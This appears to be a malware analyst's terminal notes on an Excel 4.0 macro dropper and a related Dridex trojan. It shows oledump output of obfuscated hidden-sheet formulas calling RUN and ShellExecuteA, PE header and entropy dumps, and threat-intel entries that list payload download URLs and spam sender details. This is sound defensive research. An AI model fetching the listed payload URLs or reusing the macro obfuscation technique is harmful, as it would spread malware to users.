                 0006     31 FORMULA : Cell Formula - R1953C192 len=9 ptgRef R1382C44 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R1962C214 len=9 ptgRefV R1793C135 ptgFuncVarV args 1 func CONCATENATE (0x0150)
                 "0207     16 STRING : String Value of a Formula - b'ShellExecuteA'"
                 0006     31 FORMULA : Cell Formula - R1977C226 len=9 ptgRef R1398C83 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R1980C24 len=9 ptgRef R1072C4 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R1984C26 len=12 ptgRefV R1235C100 ptgInt 545 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R1985C26 len=9 ptgRef R739C238 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R1985C225 len=9 ptgRef R637C89 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R1989C220 len=12 ptgRefV R1544C124 ptgInt 500 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R1997C5 len=9 ptgRef R412C226 ptgFuncVarV args 1 func RUN (0x8011)

┌──(kali㉿kali)-[~/Downloads/c38-xlm-macros]
└─$
```

 - https://www.virustotal.com/gui/url/f267da01b0fabf7c2947b55f179c5850984645d0a66e0bd12ad3013cc7f2cdf7
     - 11 / 90
     - alphaMountain.ai: Phishing
     - Avira: Malware
     - BitDefender: Malware
     - CyRadar: Malicious
     - Forcepoint ThreatSeeker: Malicious
     - G-Data: Malware
     - Lionic: Malicious
     - Seclookup: Malicious
     - Sophos: Malware
     - Webroot: Malicious
     - Xcitium Verdict Cloud: Phishing
 - https://bazaar.abuse.ch/sample/7103c9d1c2a64b80a4b69e3d91487b602fd4ede836722fa9c0daf4fe09a2b7cd/
     - SHA256 hash: 7103c9d1c2a64b80a4b69e3d91487b602fd4ede836722fa9c0daf4fe09a2b7cd
     - SHA3-384 hash:  df502cf6d74411459c6c67a51826ebce117b4e1fa7bbe8da0bfe1c9c4a017d95fca75838f57a3b9be7f7eba8b54090f6
     - SHA1 hash:  3d6253901688db87fe9e3299cb61c9118b16ba0b
     - MD5 hash:   f66682f19ae1531d64fc9cf409202e42
     - First seen:  2020-04-02 15:52:06 UTC
     - Last seen:  2020-04-02 16:50:20 UTC
     - File type:   Executable exe
     - MIME type:  application/x-dosexec
     - Threatray:  292 similar samples on MalwareBazaar
     - Abuse_ch:
         - Dridex malspam campaign sent from GMX mailservers (compromised email accounts?), example:
             - HELO: mout.gmx.net
             - Sending IP: 212.227.15.15
             - From: Daphna Carri <January.Fejes86848@gmx.com>
             - Subject: Invoice Due #854962
             - Attachment: 854962.xls
         - Dridex payload URLs:
             - http://rilaer.com/IfAmGZIJjbwzvKNTxSPM/ixcxmzcvqi.exe
             - http://lialer.com/wFBIQQUccZOdYQKJvhxm/ejrwqokckt.exe
 - https://www.virustotal.com/gui/file/7103c9d1c2a64b80a4b69e3d91487b602fd4ede836722fa9c0daf4fe09a2b7cd
     - 59 / 73
     - Popular threat label: trojan.zenpak/dridex
     - Creation Time: 2020-04-03 09:12:27 UTC
     - First Submission: 2020-04-02 15:43:36 UTC

```
┌──(kali㉿kali)-[~/Downloads]
└─$ ProgramExecutableAnalyzer.py malwares/7103c9d1c2a64b80a4b69e3d91487b602fd4ede836722fa9c0daf4fe09a2b7cd.exe

ProgramExecutableAnalyzer  Copyright (C) 2023  Maurice Lambert
This program comes with ABSOLUTELY NO WARRANTY.
This is free software, and you are welcome to redistribute it
under certain conditions.


EntropyAnalysis  Copyright (C) 2023, 2024  Maurice Lambert
This program comes with ABSOLUTELY NO WARRANTY.
This is free software, and you are welcome to redistribute it
under certain conditions.

Cannot check the siganture on Linux or from URL or STDIN

Data name                 Position             Data hexadecimal                         Data                 Information

*************************************************************** DOS Headers ***************************************************************

Magic                     00000000-00000002    4d5a                                     MZ                   Mark Zbikowski magic (MZ)
Bytes on last page        00000002-00000004    9000                                     ..                   Bytes in last page: 144
Pages in file             00000004-00000006    0300                                     ..                   3 pages in file.
Relocations               00000006-00000008    0000                                     ..                   0 relocations.
Size of header            00000008-0000000a    0400                                     ..                   MSDOS header file 4
Initial SS value          0000000e-00000010    0000                                     ..                   Stack segment module: 0
Initial SP value          00000010-00000012    b800                                     ..                   SP register: 184
Initial IP value          00000014-00000016    0000                                     ..                   IP register: 0
Initial CS value          00000016-00000018    0000                                     ..                   CS relative position: 0
Address of relocation     00000018-0000001a    4000                                     @.                   Offset relocation table: 64
Overlay number            0000001a-0000001c    0000                                     ..                   Main executable
Address PE magic bytes    0000003c-00000040    c4000000                                 ....                 PE offset: 196

************************************************************** Rich Headers ***************************************************************

Checksum                  00000140-00000144    c4d76d5f                                 ..m_                 1601034180
Calcul checksum           00000140-00000144    ca2a4661                                 .*Fa                 Invalid checksum
Rich header               00000104-00000140    00837809                                 ..x.                 [ C ] VS2008 SP1 build 30729
Rich header               00000104-00000140    00ab9d1b                                 ....                 [C++] VS2010 SP1 build 40219
Rich header               00000104-00000140    00cceb9b                                 ....                 [LNK] VS2012 UPD2 build 60315 (*)
Rich header               00000104-00000140    00de7803                                 ..x.                 [LNK] VS2013 UPD3 build 30723 (*)
Rich header               00000104-00000140    00010000                                 ....                 [---] Unmarked objects

*************************************************************** NT Headers ****************************************************************

PE magic bytes            000000c4-000000c8    50450000                                 PE..                 Program Executable magic (PE)

************************************************************** File Headers ***************************************************************

Machine                   000000c8-000000ca    4c01                                     L.                   Intel I386/I486/I586
Number of sections        000000ca-000000cc    0800                                     ..                   8 sections
DateTimeStamp             000000cc-000000d0    fbfd865e                                 ...^                 Fri Apr  3 11:12:27 2020
Size Optional Header      000000d8-000000da    e000                                     ..                   Optional headers size: 224
Characteristics           000000da-000000dc    0201                                     ..                   Image only - can be run
Characteristics           000000da-000000dc    0201                                     ..                   32 bit word architecture
Characteristics           000000da-000000dc    0201                                     ..                   No debug informations


************************************************************ Optional Headers *************************************************************

Magic                     000000dc-000000de    0b01                                     ..                   PE32 magic
MajorVersion              000000de-000000df    0c                                       .                    Major linker version: 12
MinorVersion              000000df-000000e0    01                                       .                    Minor linker version: 1
SizeOfCode                000000e0-000000e4    00400000                                 .@..                 .text section size: 16384
SizeInitData              000000e4-000000e8    00900300                                 ....                 .data section size: 233472
SizeUnInitData            000000e8-000000ec    00000000                                 ....                 .bss section size: 0
AddressEntryPoint         000000ec-000000f0    10320000                                 .2..                 _start position: 12816
BaseOfCode                000000f0-000000f4    00100000                                 ....                 .text position: 4096
BaseOfData                000000f4-000000f8    00500000                                 .P..                 .data position: 20480
ImageBase                 000000f8-000000fc    00004000                                 ..@.                 Loaded position: (4194304)
SectionAlignment          000000fc-00000100    00100000                                 ....                 Section alignment: 4096
FileAlignment             00000100-00000104    00100000                                 ....                 File alignment: 4096
MajorOsVersion            00000104-00000106    0500                                     ..                   Major OS version: 5
MinorOsVersion            00000106-00000108    0000                                     ..                   Minor OS version: 0
MajorImageVersion         00000108-0000010a    0500                                     ..                   Maj Image version: 5
MinorImageVersion         0000010a-0000010c    0000                                     ..                   Min Image version: 0
MajorSubsystemVersion     0000010c-0000010e    0500                                     ..                   Maj SubSystem version: 5
MinorSubsystemVersion     0000010e-00000110    0000                                     ..                   Min SubSystem version: 0
Win32VersionValue         00000110-00000114    00000000                                 ....                 Win32 version: 0
SizeOfImage               00000114-00000118    00e00300                                 ....                 Image (memory) size: 253952
SizeOfHeaders             00000118-0000011c    00100000                                 ....                 Headers size: 4096
CheckSum                  0000011c-00000120    00000000                                 ....                 Checksum: 0
Subsystem                 00000120-00000122    0300                                     ..                   Windows console subsystem
DllCharacteristics        00000122-00000124    40a1                                     @.                   DLL can be relocated
DllCharacteristics        00000122-00000124    40a1                                     @.                   NX compatible
DllCharacteristics        00000122-00000124    40a1                                     @.                   Isolation aware
DllCharacteristics        00000122-00000124    40a1                                     @.                   WDM driver
DllCharacteristics        00000122-00000124    40a1                                     @.                   Terminal Server aware
SizeOfStackReserve        00000124-00000128    00001000                                 ....                 1048576 bytes reserved (stack)
SizeOfStackCommit         00000128-0000012c    00100000                                 ....                 Stack commit size: 4096
SizeOfHeapReserve         0000012c-00000130    00001000                                 ....                 1048576 bytes reserved (heap)
SizeOfHeapCommit          00000134-00000138    00100000                                 ....                 Heap commit size: 4096

************************************************************ Data Directories *************************************************************

ExportSymbolsTable        0000013c-00000144    0000000000000000                         ........             Size: 0 ; RVA: 0
ImportSymbolsTable        00000144-0000014c    28c0000064000000                         (...d...             Size: 100 ; RVA: 49192
ResourceTable             0000014c-00000154    00700300a0550000                         .p...U..             Size: 21920 ; RVA: 225280
ExceptionTable            00000154-0000015c    0000000000000000                         ........             Size: 0 ; RVA: 0
CertificateTable          0000015c-00000164    000800001c000000                         ........             Size: 28 ; RVA: 2048
BaseRelocationTable       00000164-0000016c    00d00300fc030000                         ........             Size: 1020 ; RVA: 249856
DebuggingInformation      0000016c-00000174    20b3000038000000                          ...8...             Size: 56 ; RVA: 45856
ArchitectureData          00000174-0000017c    0000000000000000                         ........             Size: 0 ; RVA: 0
GlobalPointerRegister     0000017c-00000184    0000000000000000                         ........             Size: 0 ; RVA: 0
ThreadStorageTable        00000184-0000018c    0000000000000000                         ........             Size: 0 ; RVA: 0
LoadConfigurationTable    0000018c-00000194    0000000000000000                         ........             Size: 0 ; RVA: 0
BoundImportTable          00000194-0000019c    0000000000000000                         ........             Size: 0 ; RVA: 0
ImportAddressTable        0000019c-000001a4    00c0000028000000                         ....(...             Size: 40 ; RVA: 49152
DelayImportDescriptor     000001a4-000001ac    0000000000000000                         ........             Size: 0 ; RVA: 0
CLR_Header                000001ac-000001b4    0000000000000000                         ........             Size: 0 ; RVA: 0
Reserved                  000001b4-000001bc    0000000000000000                         ........             Size: 0 ; RVA: 0

**************************************************************** Sections *****************************************************************

Section .text             000001c4-000001c8    78220000                                 x"..                 Physical address: 8824
Section .text             000001c8-000001cc    00100000                                 ....                 Virtual address: 4096
Section .text             000001cc-000001d0    00300000                                 .0..                 Size of data: 12288
Section .text             000001d0-000001d4    00100000                                 ....                 Data address: 4096
Section .text             000001e0-000001e4    20000060                                  ..`                 Executable code
Section .text             000001e0-000001e4    20000060                                  ..`                 Executed as code
Section .text             000001e0-000001e4    20000060                                  ..`                 Read permissions
Entry point section       000001e0-000001e4    20000060                                  ..`                 .text
Section .idata            000001ec-000001f0    b7020000                                 ....                 Physical address: 695
Section .idata            000001f0-000001f4    00400000                                 .@..                 Virtual address: 16384
Section .idata            000001f4-000001f8    00100000                                 ....                 Size of data: 4096
Section .idata            000001f8-000001fc    00400000                                 .@..                 Data address: 16384
Section .idata            00000208-0000020c    40200060                                 @ .`                 Initialized data
Section .idata            00000208-0000020c    40200060                                 @ .`                 Executed as code
Section .idata            00000208-0000020c    40200060                                 @ .`                 Read permissions
Section .data             00000214-00000218    a86e0000                                 .n..                 Physical address: 28328
Section .data             00000218-0000021c    00500000                                 .P..                 Virtual address: 20480
Section .data             0000021c-00000220    00700000                                 .p..                 Size of data: 28672
Section .data             00000220-00000224    00500000                                 .P..                 Data address: 20480
Section .data             00000230-00000234    400000c0                                 @...                 Initialized data
Section .data             00000230-00000234    400000c0                                 @...                 Read permissions
Section .data             00000230-00000234    400000c0                                 @...                 Write permissions
Section .idata            0000023c-00000240    36030000                                 6...                 Physical address: 822
Section .idata            00000240-00000244    00c00000                                 ....                 Virtual address: 49152
Section .idata            00000244-00000248    00100000                                 ....                 Size of data: 4096
Section .idata            00000248-0000024c    00c00000                                 ....                 Data address: 49152
Section .idata            00000258-0000025c    40000040                                 @..@                 Initialized data
Section .idata            00000258-0000025c    40000040                                 @..@                 Read permissions
Section .qdata            00000264-00000268    8a570000                                 .W..                 Physical address: 22410
Section .qdata            00000268-0000026c    00d00000                                 ....                 Virtual address: 53248
Section .qdata            0000026c-00000270    00600000                                 .`..                 Size of data: 24576
Section .qdata            00000270-00000274    00d00000                                 ....                 Data address: 53248
Section .qdata            00000280-00000284    400000c0                                 @...                 Initialized data
Section .qdata            00000280-00000284    400000c0                                 @...                 Read permissions
Section .qdata            00000280-00000284    400000c0                                 @...                 Write permissions
Section kj*--hb           0000028c-00000290    2a3e0200                                 *>..                 Physical address: 146986
Section kj*--hb           00000290-00000294    00300100                                 .0..                 Virtual address: 77824
Section kj*--hb           00000294-00000298    00400200                                 .@..                 Size of data: 147456
Section kj*--hb           00000298-0000029c    00300100                                 .0..                 Data address: 77824
Section kj*--hb           000002a8-000002ac    400000c0                                 @...                 Initialized data
Section kj*--hb           000002a8-000002ac    400000c0                                 @...                 Read permissions
Section kj*--hb           000002a8-000002ac    400000c0                                 @...                 Write permissions
Section .rsrc             000002b4-000002b8    a0550000                                 .U..                 Physical address: 21920
Section .rsrc             000002b8-000002bc    00700300                                 .p..                 Virtual address: 225280
Section .rsrc             000002bc-000002c0    00600000                                 .`..                 Size of data: 24576
Section .rsrc             000002c0-000002c4    00700300                                 .p..                 Data address: 225280
Section .rsrc             000002d0-000002d4    40000040                                 @..@                 Initialized data
Section .rsrc             000002d0-000002d4    40000040                                 @..@                 Read permissions
Section .reloc            000002dc-000002e0    fc030000                                 ....                 Physical address: 1020
Section .reloc            000002e0-000002e4    00d00300                                 ....                 Virtual address: 249856
Section .reloc            000002e4-000002e8    00100000                                 ....                 Size of data: 4096
Section .reloc            000002e8-000002ec    00d00300                                 ....                 Data address: 249856
Section .reloc            000002f8-000002fc    40000042                                 @..B                 Initialized data
Section .reloc            000002f8-000002fc    40000042                                 @..B                 Discarded as needed
Section .reloc            000002f8-000002fc    40000042                                 @..B                 Read permissions

**************************************************************** Resources ****************************************************************

Characteristics           00037000-00037004    00000000                                 ....                 0
Timestamp                 00037004-00037008    00000000                                 ....                 Thu Jan  1 01:00:00 1970
Major version             00037008-0003700a    0000                                     ..                   0
Minor version             0003700a-0003700c    0000                                     ..                   0
Entry Dialog              00037010-00037018    0500000028000080                         ....(...             5
Characteristics           00037028-0003702c    00000000                                 ....                 0
Timestamp                 0003702c-00037030    00000000                                 ....                 Thu Jan  1 01:00:00 1970
Major version             00037030-00037032    0000                                     ..                   0
Minor version             00037032-00037034    0000                                     ..                   0
Entry b'e000'             00037038-00037040    6500000078000080                         e...x...             101
Characteristics           00037078-0003707c    00000000                                 ....                 0
Timestamp                 0003707c-00037080    00000000                                 ....                 Thu Jan  1 01:00:00 1970
Major version             00037080-00037082    0000                                     ..                   0
Minor version             00037082-00037084    0000                                     ..                   0
Entry FontDir             00037088-00037090    07000000b0010000                         ........             7
Entry Size                000371b0-000371c0    a0730300f40000000000000000000000         .s..............     244
Entry String              00037018-00037020    0600000048000080                         ....H...             6
Characteristics           00037048-0003704c    00000000                                 ....                 0
Timestamp                 0003704c-00037050    00000000                                 ....                 Thu Jan  1 01:00:00 1970
Major version             00037050-00037052    0000                                     ..                   0
Minor version             00037052-00037054    0000                                     ..                   0
Entry b'?000'             00037058-00037060    3f00000038010080                         ?...8...             63
Characteristics           00037138-0003713c    00000000                                 ....                 0
Timestamp                 0003713c-00037140    00000000                                 ....                 Thu Jan  1 01:00:00 1970
Major version             00037140-00037142    0000                                     ..                   0
Minor version             00037142-00037144    0000                                     ..                   0
Entry FontDir             00037148-00037150    07000000f0020000                         ........             7
Entry Size                000372f0-00037300    70850300da0700000000000000000000         p...............     2010
Entry Version             00037020-00037028    1000000060000080                         ....`...             16
Characteristics           00037060-00037064    00000000                                 ....                 0
Timestamp                 00037064-00037068    00000000                                 ....                 Thu Jan  1 01:00:00 1970
Major version             00037068-0003706a    0000                                     ..                   0
Minor version             0003706a-0003706c    0000                                     ..                   0
Entry Cursor              00037070-00037078    0100000098010080                         ........             1
Characteristics           00037198-0003719c    00000000                                 ....                 0
Timestamp                 0003719c-000371a0    00000000                                 ....                 Thu Jan  1 01:00:00 1970
Major version             000371a0-000371a2    0000                                     ..                   0
Minor version             000371a2-000371a4    0000                                     ..                   0
Entry b'\t\x0400'         000371a8-000371b0    0904000090030000                         ........             1033
Entry Size                00037390-000373a0    b0c00300f00400000000000000000000         ................     1264

****************************************************** Version start - In resources *******************************************************

Version key               0003c0b6-0003c0d4    56535f56455253494f4e5f494e464f           VS_VERSION_INFO
Structure version         0003c0dc-0003c0e0    00000100                                 ....                 1.0
File version              0003c0e0-0003c0e8    0000050005003c00                         ......<.             3932165.327680
Product version           0003c0e8-0003c0f0    0000050005003c00                         ......<.             3932165.327680
Flags                     0003c0f0-0003c0f8    3f00000000000000                         ?.......             Flags:
Version OS                0003c0f8-0003c0fc    04000000                                 ....                 Designed for: 32-bit Windows
File type                 0003c0fc-0003c100    02000000                                 ....                 File type: DLL
Creation datetime         0003c104-0003c10c    0000000000000000                         ........             Thu Jan  1 01:00:00 1970
Version child key         0003c112-0003c12f    537472696e6746696c65496e666f             StringFileInfo
Language                  0003c136-0003c146    30003400300039003000340045003400         0.4.0.9.0.4.E.4.     en-US ; Multilingual
Attribute name            0003c14e-0003c165    436f6d70616e794e616d65                   CompanyName
Attribute value           0003c169-0003c195    Sun Microsystems, Inc.
Attribute name            0003c19e-0003c1bd    46696c654465736372697074696f6e           FileDescription
Attribute value           0003c1c1-0003c233    Java Plug-in 1.5.0_06 for Netscape Navigator (DLL Helper)
Attribute name            0003c23a-0003c251    46696c65457874656e7473                   FileExtents
Attribute value           0003c255-0003c257    20
Attribute name            0003c25e-0003c277    46696c654f70656e4e616d65                 FileOpenName
Attribute value           0003c279-0003c2db    Java(TM) Virtual Machine for Netscape and Mozilla
Attribute name            0003c2e2-0003c2f9    46696c6556657273696f6e                   FileVersion
Attribute value           0003c2fd-0003c30d    352e302e36302e35                         5.0.60.5
Attribute name            0003c316-0003c32f    46756c6c2056657273696f6e                 Full Version
Attribute value           0003c331-0003c349    312e352e305f30362d623035                 1.5.0_06-b05
Attribute name            0003c352-0003c36b    496e7465726e616c4e616d65                 InternalName
Attribute value           0003c36d-0003c3cf    Java(TM) Virtual Machine for Netscape and Mozilla
Attribute name            0003c3d6-0003c3f3    4c6567616c436f70797269676874             LegalCopyright
Attribute value           0003c3f5-0003c415    436f7079726967687420a92032303034         Copyright . 2004
Attribute name            0003c41e-0003c42f    4d494d4554797065                         MIMEType
Attribute value           0003c431-0003c45b    application/x-java-vm
Attribute name            0003c462-0003c483    4f726967696e616c46696c656e616d65         OriginalFilename
Attribute value           0003c485-0003c49d    4e504f4a493631302e646c6c                 NPOJI610.dll
Attribute name            0003c4a6-0003c4bd    50726f647563744e616d65                   ProductName
Attribute value           0003c4c1-0003c523    Java(TM) 2 Platform Standard Edition 5.0 Urdate 6
Attribute name            0003c52a-0003c547    50726f6475637456657273696f6e             ProductVersion
Attribute value           0003c549-0003c559    352e302e36302e35                         5.0.60.5
Version child length      0003c55a-0003c55c    0000                                     ..                   0
Version child value length 0003c55c-0003c55e    4400                                     D.                   68
Version child type        0003c55e-0003c560    0000                                     ..                   0
Version child key         0003c560-0003c561

******************************************************* Version end - In resources ********************************************************


*********************************************************** Functions imported ************************************************************

DateTimeStamp             0000c02c-0000c030    00000000                                 ....                 Thu Jan  1 01:00:00 1970
Name                      0000c0c6-0000c0d2    57494e53504f4f4c2e445256                 WINSPOOL.DRV
Function name             0000c0b6-0000c0c6    4765745072696e7465724461746157           GetPrinterDataW
DateTimeStamp             0000c040-0000c044    00000000                                 ....                 Thu Jan  1 01:00:00 1970
Name                      0000c0e0-0000c0e9    47444933322e646c6c                       GDI32.dll
Function name             0000c0d6-0000c0df    476469466c757368                         GdiFlush
DateTimeStamp             0000c054-0000c058    00000000                                 ....                 Thu Jan  1 01:00:00 1970
Name                      0000c12a-0000c136    4b45524e454c33322e646c6c                 KERNEL32.dll
Function name             0000c0ec-0000c0fd    4765744d6f64756c6548616e646c6541         GetModuleHandleA
Function name             0000c112-0000c129    GetProcessAffinityMask
Function name             0000c100-0000c10f    47657450726f6341646472657373             GetProcAddress
DateTimeStamp             0000c068-0000c06c    00000000                                 ....                 Thu Jan  1 01:00:00 1970
Name                      0000c144-0000c14e    5553455233322e646c6c                     USER32.dll
Function name             0000c13a-0000c143    47657450726f7057                         GetPropW
DateTimeStamp             0000c07c-0000c080    00000000                                 ....                 Thu Jan  1 01:00:00 1970

┌──(kali㉿kali)-[~/Downloads]
└─$ EntropyAnalysis --force-cli malwares/7103c9d1c2a64b80a4b69e3d91487b602fd4ede836722fa9c0daf4fe09a2b7cd.exe

EntropyAnalysis  Copyright (C) 2023, 2024  Maurice Lambert
This program comes with ABSOLUTELY NO WARRANTY.
This is free software, and you are welcome to redistribute it
under certain conditions.

'malwares/7103c9d1c2a64b80a4b69e3d91487b602fd4ede836722fa9c0daf4fe09a2b7cd.exe' full file entropy analysis:
000000000000-00000003e000    6.819427379388319
'malwares/7103c9d1c2a64b80a4b69e3d91487b602fd4ede836722fa9c0daf4fe09a2b7cd.exe' detailed entropy analysis:
000000000000-000000000800    1.2103282365772958
0000000009ec-0000000011ec    2.107723146617861
0000000013d8-000000001bd8    6.166738951963282
000000001dc4-0000000025c4    6.338364929745526
0000000027b0-000000002fb0    6.33805000593658
00000000319c-00000000399c    0.3971595275997528
000000003b88-000000004388    2.423375846077985
000000004574-000000004d74    0.0
000000004f60-000000005760    0.0
00000000594c-00000000614c    0.0
000000006338-000000006b38    0.0
000000006d24-000000007524    4.9583676295767685
000000007710-000000007f10    7.91814302515717
0000000080fc-0000000088fc    7.905941026429332
000000008ae8-0000000092e8    7.9002342391009055
0000000094d4-000000009cd4    7.909077608783376
000000009ec0-00000000a6c0    7.889456257202101
00000000a8ac-00000000b0ac    5.547759206941851
00000000b298-00000000ba98    3.8015217795623837
00000000bc84-00000000c484    1.076969972686059
00000000c670-00000000ce70    0.0
00000000d05c-00000000d85c    0.0
00000000da48-00000000e248    0.0
00000000e434-00000000ec34    0.0
00000000ee20-00000000f620    6.322060093947207
00000000f80c-00000001000c    7.903658704762216
0000000101f8-0000000109f8    7.907801310337865
000000010be4-0000000113e4    7.898620871742592
0000000115d0-000000011dd0    7.9069884524659715
000000011fbc-0000000127bc    7.851772838744755
0000000129a8-0000000131a8    0.0
000000013394-000000013b94    0.0
000000013d80-000000014580    0.0
00000001476c-000000014f6c    7.914973004935579
000000015158-000000015958    7.912292513055433
000000015b44-000000016344    7.896036877428231
000000016530-000000016d30    7.913258654886427
000000016f1c-00000001771c    7.8999089288011834
000000017908-000000018108    7.9229542021194606
0000000182f4-000000018af4    7.903705070047628
000000018ce0-0000000194e0    7.908017171485155
0000000196cc-000000019ecc    7.90824844837976
00000001a0b8-00000001a8b8    7.921811078560991
00000001aaa4-00000001b2a4    7.90066104547425
00000001b490-00000001bc90    7.904538874524392
00000001be7c-00000001c67c    7.904058641032544
00000001c868-00000001d068    7.926967565327549
00000001d254-00000001da54    7.890762977025136
00000001dc40-00000001e440    7.9057288481864525
00000001e62c-00000001ee2c    7.9023421264635845
00000001f018-00000001f818    7.899406229476063
00000001fa04-000000020204    7.911414692396891
0000000203f0-000000020bf0    7.913088144294595
000000020ddc-0000000215dc    7.908703191351213
0000000217c8-000000021fc8    7.903420961610643
0000000221b4-0000000229b4    7.9163467010794575
000000022ba0-0000000233a0    7.9045304051851915
00000002358c-000000023d8c    7.904897518245806
000000023f78-000000024778    7.912233408014008
000000024964-000000025164    7.898916869903972
000000025350-000000025b50    7.9258530008674555
000000025d3c-00000002653c    7.904064477374384
000000026728-000000026f28    7.921250943587202
000000027114-000000027914    7.888872857185862
000000027b00-000000028300    7.905733348304561
0000000284ec-000000028cec    7.914314004139116
000000028ed8-0000000296d8    7.919346051185014
0000000298c4-00000002a0c4    7.910328891712932
00000002a2b0-00000002aab0    7.92015769923731
00000002ac9c-00000002b49c    7.926688810860434
00000002b688-00000002be88    7.906270952785861
00000002c074-00000002c874    7.914291966115742
00000002ca60-00000002d260    7.912530937709754
00000002d44c-00000002dc4c    7.915887458061611
00000002de38-00000002e638    7.9197227840104265
00000002e824-00000002f024    7.905728910313945
00000002f210-00000002fa10    7.911051166376223
00000002fbfc-0000000303fc    7.922966107469249
0000000305e8-000000030de8    7.909429143887274
000000030fd4-0000000317d4    7.901541020823536
0000000319c0-0000000321c0    7.910636918597027
0000000323ac-000000032bac    7.908589902751756
000000032d98-000000033598    7.896899907909955
000000033784-000000033f84    7.903521132222414
000000034170-000000034970    7.905569394635697
000000034b5c-00000003535c    7.912911311262714
000000035548-000000035d48    7.914471250677964
000000035f34-000000036734    7.9018985146891945
000000036920-000000037120    0.4421753806934399
00000003730c-000000037b0c    3.435638807975373
000000037cf8-0000000384f8    3.5086958904719947
0000000386e4-000000038ee4    3.32367588176698
0000000390d0-0000000398d0    3.1930883252689704
000000039abc-00000003a2bc    3.2051615496917325
00000003a4a8-00000003aca8    3.7052476105410252
00000003ae94-00000003b694    3.798442592291054
00000003b880-00000003c080    5.694134937825071
00000003c26c-00000003ca6c    1.6754328921944994
00000003cc58-00000003d458    3.7702333801434573
00000003d644-00000003de44    0.0
00000003e030-00000003e830    0.0

┌──(kali㉿kali)-[~/Downloads]
└─$
```

```
┌──(kali㉿kali)-[~/Downloads/c38-xlm-macros]
└─$ python oledump.py sample2-b5d469a07709b5ca6fee934b1e5e8e38.bin -p plugin_biff.py --pluginoptions '-x' 
  1:      4096 '\x05DocumentSummaryInformation'
  2:       236 '\x05SummaryInformation'
  3:    159084 'Workbook'
               Plugin: BIFF plugin 
                 0085     14 BOUNDSHEET : Sheet Information - worksheet or dialog sheet, visible - Sheet1
                 0085     18 BOUNDSHEET : Sheet Information - Excel 4.0 macro sheet, very hidden - CSHykdYHvi
                 "0018     29 LABEL : Cell Value, String Constant - _xlfn.CONCAT hidden len=2 ptgErr  *INCOMPLETE FORMULA PARSING* Remaining, unparsed expression: b'\\x1d'"
                 0018     23 LABEL : Cell Value, String Constant - built-in-name 1 Auto_Open len=7 ptgRef3d Sheet1!R727C10 
                 0006     28 FORMULA : Cell Formula - R1C1 len=6 ptgInt 61 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     27 FORMULA : Cell Formula - R1C2 len=5 ptgExp R1C2 
                 0207      4 STRING : String Value of a Formula - 
                 0006     27 FORMULA : Cell Formula - R1C3 len=5 ptgExp R1C2 
                 0207      4 STRING : String Value of a Formula - 
                 0006     27 FORMULA : Cell Formula - R1C4 len=5 ptgExp R1C2 
                 0207      4 STRING : String Value of a Formula - 
                 0006     27 FORMULA : Cell Formula - R1C5 len=5 ptgExp R1C2 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R1C6 len=6 ptgInt 61 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     27 FORMULA : Cell Formula - R1C7 len=5 ptgExp R1C2 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R1C8 len=6 ptgInt 61 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     27 FORMULA : Cell Formula - R1C9 len=5 ptgExp R1C2 
                 0207      4 STRING : String Value of a Formula - 
                 0006    276 FORMULA : Cell Formula - R1C10 len=254 ptgRefV R1C1 ptgRefV R2C1 ptgConcat ptgRefV R4C1 ptgConcat ptgRefV R5C1 ptgConcat ptgRefV R6C1 ptgConcat ptgRefV R7C1 ptgConcat ptgRefV R8C1 ptgConcat ptgRefV R9C1 ptgConcat ptgRefV R11C1 ptgConcat ptgRefV R12C1 ptgConcat ptgRefV R13C1 ptgConcat ptgRefV R14C1 ptgConcat ptgRefV R15C1 ptgConcat ptgRefV R16C1 ptgConcat ptgRefV R17C1 ptgConcat ptgRefV R18C1 ptgConcat ptgRefV R19C1 ptgConcat ptgRefV R21C1 ptgConcat ptgRefV R22C1 ptgConcat ptgRefV R23C1 ptgConcat ptgRefV R24C1 ptgConcat ptgRefV R25C1 ptgConcat ptgRefV R26C1 ptgConcat ptgRefV R28C1 ptgConcat ptgRefV R29C1 ptgConcat ptgRefV R30C1 ptgConcat ptgRefV R31C1 ptgConcat ptgRefV R32C1 ptgConcat ptgRefV R33C1 ptgConcat ptgRefV R34C1 ptgConcat ptgRefV R35C1 ptgConcat ptgRefV R36C1 ptgConcat ptgRefV R37C1 ptgConcat ptgRefV R38C1 ptgConcat ptgRefV R39C1 ptgConcat ptgRefV R40C1 ptgConcat ptgRefV R41C1 ptgConcat ptgRefV R42C1 ptgConcat ptgRefV R43C1 ptgConcat ptgRefV R44C1 ptgConcat ptgRefV R45C1 ptgConcat ptgRef R2C11 ptgFuncVarV args 2 func FORMULA (0x8060) 
                 0006     28 FORMULA : Cell Formula - R2C1 len=6 ptgInt 73 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R2C2 len=6 ptgInt 73 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R2C3 len=6 ptgInt 73 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R2C4 len=6 ptgInt 73 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R2C5 len=6 ptgInt 73 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
                 0006     28 FORMULA : Cell Formula - R2C6 len=6 ptgInt 67 ptgFuncV CHAR (0x006f) 
                 0207      4 STRING : String Value of a Formula - 
